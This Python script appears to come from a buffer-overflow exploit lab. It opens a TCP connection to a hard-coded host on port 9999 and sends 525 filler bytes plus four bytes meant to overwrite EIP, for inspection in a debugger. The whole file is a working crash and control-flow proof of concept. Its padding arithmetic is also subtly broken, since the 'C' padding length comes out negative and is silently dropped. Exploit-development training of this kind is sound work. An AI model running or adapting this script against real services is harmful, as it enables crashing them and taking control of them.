#!/usr/bin/python3
import socket
import sys

target_ip = "10.10.1.129"
target_port = 9999

# Replace this with your confirmed offset value after pattern_offset
offset = 525

try:
    # Build payload:
    # 'A' * offset + 'B' * 4 (to overwrite EIP) + 'C' * padding (optional)
    payload = b"A" * offset + b"B" * 4 + b"C" * (200 - offset - 4)  

    # Connect to target
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((target_ip, target_port))

    # Send payload
    # If your server expects commands like vulnserver.exe, include prefix; otherwise, just raw payload
    data = payload
    s.send(data)
    s.close()
    print(f"Payload sent with offset {offset}, check EIP in debugger.")
except Exception as e:
    print(f"Could not connect or send payload: {e}")
    sys.exit()

